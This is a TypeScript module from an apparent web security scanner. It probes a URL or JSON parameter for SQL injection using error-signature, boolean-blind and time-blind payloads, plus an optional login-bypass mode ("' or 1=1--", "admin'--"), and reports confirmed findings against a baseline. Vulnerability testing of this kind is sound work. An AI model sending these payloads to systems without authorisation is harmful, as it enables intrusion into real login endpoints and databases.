import { differential, type Variant } from "../strategies/differential.js";
import { normalizeBody, charSimilarity, escapeRegex } from "../core/text.js";
import type { MissReason, Verdict } from "../core/verdict.js";
import { writeArtifact } from "../core/artifacts.js";

/** SQL injection differential probe: syntax-error oracles (quote balancing),
 *  boolean blind (AND 1=1 vs AND 1=2), time-based (sleep, bounded),
 *  and authentication-bypass grammar. Verdicts require differential proof:
 *  error-signature, boolean divergence, or timing divergence vs controls.
 *  The error-signature regex, the ≥2800ms time oracle and the boolean-pair
 *  comparison are module-local; baseline collection, the variant loop and the
 *  per-response verdict (login wall / soft-404 / WAF / denial / shell cannot
 *  carry evidence) come from strategies/differential + core/verdict. */

export interface SqliInput {
  readonly url: string;
  readonly method?: string;
  /** param location+name template: ?q=VALUE query default; body:{...,"q":"VALUE"} via bodyTemplate */
  readonly param: string;
  readonly in?: "query" | "body";
  readonly bodyTemplate?: string;
  readonly outputRoot: string;
  readonly cookie?: string;
  readonly bearer?: string;
  readonly headers?: Record<string, string>;
  readonly proxy?: string;
  readonly timeoutMs?: number;
  /** authentication-bypass mode: target is a login endpoint, success = auth response */
  readonly authBypass?: boolean;
}
export interface SqliCase {
  readonly payload: string;
  readonly technique: string;
  readonly status: number;
  readonly ms: number;
  readonly len: number;
  readonly signal: string | null;
}
export interface SqliResult {
  readonly probed: number;
  readonly confirmed: { technique: string; payload: string; evidence: string }[];
  readonly leads: { technique: string; payload: string; evidence: string }[];
  readonly cases: SqliCase[];
  readonly artifacts: { path: string; bytes: number }[];
}

const ERR_SIG = /sqlITE|syntax error|unterminated|sqlite3?\\.(?:OperationalError|DatabaseError)|SQLException|SQLSTATE|pg_query|mysql_fetch|ORA-\\d{5}|bad SQL|near \\".+?\\": syntax error|Unexpected path|error in your SQL syntax|Unclosed quotation mark|Doctrine\\\\\\\\DBAL|PDOException|Microsoft OLE DB Provider for SQL Server|PostgreS?QL.{0,40}ERROR|ERROR:.{0,40}(?:syntax|relation|column)/i;
/** Time-blind oracle: a payload that asks for a 3s delay is confirmed at this response time. */
const TIME_BLIND_MS = 2800;
/** Login-page re-render tolerance: an auth-bypass hit must differ from the baseline page by more than this. */
const AUTH_BYPASS_SIM_MAX = 0.95;

/** Reasons for which a response is a generic non-evidence page: whatever it says,
 *  a WAF block, a login wall, a soft-404, an SPA shell or a 200 denial cannot be
 *  an injection oracle. A plain 4xx/5xx is NOT in this set — an error page is a
 *  legitimate probe outcome (often the hit itself) and is gated by the signature rules below. */
const NON_EVIDENCE: ReadonlySet<MissReason> = new Set<MissReason>(["waf-blocked", "login-redirect", "login-page", "soft-404", "shell-page", "deniedish-200", "redirect"]);

/** The engine's verdict, read the SQLi way: a hit, or a miss for a reason that still allows an oracle (plain 4xx/5xx). */
const carriesEvidence = (v: Verdict): boolean => v.kind === "hit" || !NON_EVIDENCE.has(v.reason);

/** What one variant is, keyed by the engine's case.variant. `group` pairs the boolean branches. */
interface Meta { readonly payload: string; readonly technique: string; readonly group: number }
const QUOTES = ["'", "\"", "`", "'\"", "\\'"] as const;
/** [truthy, falsy]; the middle pair is prefixed with the baseline value (numeric context). */
const BOOLEAN_PAIRS = [[`' AND '1'='1`, `' AND '1'='2`], [`AND 1=1`, `AND 1=2`], [`' OR '1'='1`, `' OR '1'='2`]] as const;
const TIME_PAYLOADS = ["' || (SELECT sqlite_sleep(3000)) || '", "'; SELECT pg_sleep(3)--", "' AND SLEEP(3)--", "1;WAITFOR DELAY '0:0:3'--"] as const;
const AUTH_BYPASS_PAYLOADS = ["' or 1=1--", "' or true--", "' or '1'='1", "admin'--", "' UNION SELECT 1--"] as const;

export const probeSqli = async (input: SqliInput): Promise<SqliResult> => {
  const method = input.method ?? (input.in === "body" ? "POST" : "GET");
  const where = input.in ?? "query";
  const baseValue = where === "body"
    ? (input.bodyTemplate ? String(new RegExp(`"${escapeRegex(input.param)}"\\\\s*:\\\\s*"([^"]*)"`).exec(input.bodyTemplate)?.[1] ?? "") : "")
    : (new URL(input.url).searchParams.get(input.param) ?? "");
  const headers: Record<string, string> = { ...(input.bearer ? { authorization: `Bearer ${input.bearer}` } : {}), ...(input.headers ?? {}) };
  /** The request that carries one payload — baseline and variants share it. */
  const wire = (payload: string) => {
    let url = input.url; let body: string | undefined;
    if (where === "body") {
      const tpl = input.bodyTemplate ?? "{}";
      body = tpl.replace(new RegExp(`("${escapeRegex(input.param)}"\\\\s*:\\\\s*")([^"]*)(")`), `$1${payload.replace(/\\$/g, "$$$$")}$3`);
    } else { const u = new URL(input.url); u.searchParams.set(input.param, payload); url = u.toString(); }
    return { url, body, method, headers: body ? { "content-type": "application/json", ...headers } : headers, identity: { kind: "cookie", value: input.cookie } as const };
  };

  // Variants in the order the probe has always sent them: quotes, boolean pairs (truthy then
  // falsy, paired by group), time-blind, then auth-bypass only when requested.
  const meta = new Map<string, Meta>();
  const variants: Variant[] = [];
  const add = (payload: string, technique: string, group: number): void => {
    const name = `${group}:${payload}`;
    meta.set(name, { payload, technique, group });
    variants.push({ name, mutate: () => wire(payload) });
  };
  QUOTES.forEach((q, i) => add(q, "", i));
  const pairBase = baseValue || "1";
  BOOLEAN_PAIRS.forEach(([t, f], i) => {
    const prefix = i === 1 ? `${pairBase} ` : "";
    add(prefix + t, "boolean-blind", 100 + i); add(prefix + f, "boolean-blind", 100 + i);
  });
  TIME_PAYLOADS.forEach((p, i) => add(p, "time-blind", 200 + i));
  if (input.authBypass === true) AUTH_BYPASS_PAYLOADS.forEach((p, i) => add(p, "auth-bypass", 300 + i));

  // The engine keeps a 160-char body prefix; the error regex and the auth-bypass similarity read the
  // full body, so the oracle records it. Every evidence decision happens after the loop against the
  // engine's verdict (a boolean pair needs both branches, so it cannot be judged per response).
  const full = new Map<string, string>();
  const r = await differential(wire(baseValue), variants, {
    outputRoot: input.outputRoot,
    artifactName: "sqli_cases.json",
    proxy: input.proxy,
    timeoutMs: input.timeoutMs ?? 15_000,
    // Error signatures live on 5xx bodies that judge names "error" — the oracle must see every response.
    oracleOnAny: true,
    oracle: ({ response, variant }) => { full.set(variant.name, response.body); return false; },
  });

  const base = r.baseline;
  const baseSig = base ? ERR_SIG.test(base.body) : false;
  const baselineCase: SqliCase = { payload: "(baseline)", technique: "baseline", status: base?.status ?? 0, ms: base?.ms ?? 0, len: base?.bytes ?? 0, signal: baseSig ? "error-signature" : null };
  const bodyOf = (c: { variant: string }): string => full.get(c.variant) ?? "";
  const cases: SqliCase[] = [baselineCase, ...r.cases.map((c): SqliCase => ({ payload: meta.get(c.variant)!.payload, technique: meta.get(c.variant)!.technique, status: c.status, ms: c.ms, len: c.bytes, signal: ERR_SIG.test(bodyOf(c)) ? "error-signature" : null }))];

  const confirmed: SqliResult["confirmed"] = [];
  const leads: SqliResult["leads"] = [];
  const mOf = (c: { variant: string }): Meta => meta.get(c.variant)!;
  const missName = (v: Verdict): string => v.kind === "miss" ? v.reason : "non-evidence";

  // 1) 语法oracle: 单引号/双引号/反引号 → 错误签名. The signature must be NEW relative to
  //    the baseline (a baseline that already leaks errors proves nothing) and sit on real content.
  for (const c of r.cases) {
    const m = mOf(c);
    if (m.technique !== "") continue;
    if (!ERR_SIG.test(bodyOf(c)) || baseSig) continue;
    if (carriesEvidence(c.verdict)) confirmed.push({ technique: "error-oracle", payload: m.payload, evidence: `SQL error signature absent from baseline (status ${c.status}, ${c.bytes}B vs baseline ${baselineCase.status}/${baselineCase.len}B)` });
    else leads.push({ technique: "error-oracle", payload: m.payload, evidence: `SQL error text on a ${missName(c.verdict)} page — not an oracle (${c.verdict.evidence})` });
  }
  // 2) 布尔盲注: AND 1=1 vs AND 1=2 (数值上下文) / ' AND '1'='1 vs ' AND '1'='2 (字符串上下文)
  for (let g = 0; g < BOOLEAN_PAIRS.length; g++) {
    const pair = r.cases.filter((c) => mOf(c).group === 100 + g);
    if (pair.length !== 2) continue;
    const [truthy, falsy] = pair as [typeof r.cases[number], typeof r.cases[number]];
    // Both branches must be real content: a login wall or WAF page answering one branch is a miss, not a divergence.
    if (!carriesEvidence(truthy.verdict) || !carriesEvidence(falsy.verdict)) continue;
    const diverge = truthy.status !== falsy.status || truthy.bytes !== falsy.bytes;
    const label = `${mOf(truthy).payload} / ${mOf(falsy).payload}`;
    if (truthy.status === baselineCase.status && truthy.status !== falsy.status && truthy.status >= 200 && truthy.status < 300) {
      confirmed.push({ technique: "boolean-blind", payload: label, evidence: `truthy ${truthy.status}/${truthy.bytes}B vs falsy ${falsy.status}/${falsy.bytes}B — boolean context proven` });
    } else if (diverge && truthy.bytes !== falsy.bytes && Math.abs(truthy.bytes - falsy.bytes) > 2) {
      leads.push({ technique: "boolean-blind", payload: label, evidence: `length divergence ${truthy.bytes}B vs ${falsy.bytes}B (statuses ${truthy.status}/${falsy.status})` });
    }
  }
  // 3) 时间盲注(有界): sqlite/pgsql/mysql 各一句, 3s阈值 — timing is compared here (judge has no clock),
  //    but only counted when the response is real content: a WAF/login/soft-404 page that arrives late is not an oracle.
  for (const c of r.cases) {
    const m = mOf(c);
    if (m.technique !== "time-blind") continue;
    if (c.ms < TIME_BLIND_MS || baselineCase.ms >= TIME_BLIND_MS) continue;
    if (carriesEvidence(c.verdict)) confirmed.push({ technique: "time-blind", payload: m.payload, evidence: `${c.ms}ms response vs ${baselineCase.ms}ms baseline (${c.verdict.evidence})` });
    else leads.push({ technique: "time-blind", payload: m.payload, evidence: `${c.ms}ms but ${missName(c.verdict)}: ${c.verdict.evidence}` });
  }
  // 4) 认证绕过模式: 目标为login时, 特征payload直接判 — a hit is an auth response the baseline did not give
  if (input.authBypass === true) {
    for (const c of r.cases) {
      const m = mOf(c);
      if (m.technique !== "auth-bypass") continue;
      // judge decides whether the response is real content (not the login page re-rendered, not a WAF/soft-404 page).
      if (!carriesEvidence(c.verdict)) continue;
      const sim = charSimilarity(normalizeBody(base?.body ?? ""), normalizeBody(bodyOf(c)));
      if (c.status >= 200 && c.status < 300 && c.bytes > Math.max(baselineCase.len * 0.5, 50) && sim < AUTH_BYPASS_SIM_MAX) {
        confirmed.push({ technique: "auth-bypass", payload: m.payload, evidence: `authentication material returned (status ${c.status}, ${c.bytes}B vs baseline ${baselineCase.len}B, sim ${sim.toFixed(2)}, ${c.verdict.evidence})` });
      }
    }
  }

  const artifacts = [
    r.artifact,
    await writeArtifact(input.outputRoot, "sqli_findings.md", ["# SQL injection", "", `confirmed: ${confirmed.length}, leads: ${leads.length}`, "", ...confirmed.map(f => `- **CONFIRMED [${f.technique}]** \`${f.payload.slice(0, 80)}\` — ${f.evidence}`), ...leads.map(f => `- lead [${f.technique}] \`${f.payload.slice(0, 80)}\` — ${f.evidence}`)].join("\n")),
  ];
  return { probed: cases.length, confirmed, leads, cases, artifacts };
};
